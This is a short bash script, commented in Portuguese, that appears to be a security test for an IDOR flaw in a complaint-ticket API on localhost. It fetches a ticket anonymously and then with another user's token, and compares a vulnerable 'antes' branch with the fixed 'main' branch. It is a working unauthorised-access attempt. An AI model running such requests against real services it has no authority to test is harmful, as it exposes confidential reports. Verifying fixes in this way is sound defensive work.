#!/usr/bin/env bash
# ==============================================================================
# Ataque #2 - IDOR em ticket de denuncia (OWASP A01:2025)
# O que tenta fazer:
#   1. Consulta GET /api/v1/reports/ticket/<PROTOCOLO> de forma anonima.
#   2. Consulta o mesmo ticket autenticado como outro usuario comum (Usuario B).
# Uso: ./02-idor-ticket.sh <PROTOCOLO_OU_ID> [TOKEN_USUARIO_B]
# Resultado esperado na branch "antes": HTTP 200 expondo dados da denuncia.
# Resultado esperado na branch "main": HTTP 401 (anonimo) e HTTP 403 (Usuario B).
# ==============================================================================
BASE_URL="${BASE_URL:-http://localhost:3000/api/v1}"
TICKET_ID="${1:-TK-EXEMPLO}"
TOKEN_B="${2:-}"

echo "[1/2] Acesso anonimo ao ticket $TICKET_ID..."
curl -s -i "$BASE_URL/reports/ticket/$TICKET_ID" | head -n 15

if [ -n "$TOKEN_B" ]; then
  echo -e "\n[2/2] Acesso por outro usuario comum (User B) ao ticket $TICKET_ID..."
  curl -s -i -H "Authorization: Bearer $TOKEN_B" "$BASE_URL/reports/ticket/$TICKET_ID" | head -n 15
else
  echo -e "\n[INFO] Informe o TOKEN_USUARIO_B como segundo argumento para testar acesso horizontal."
fi
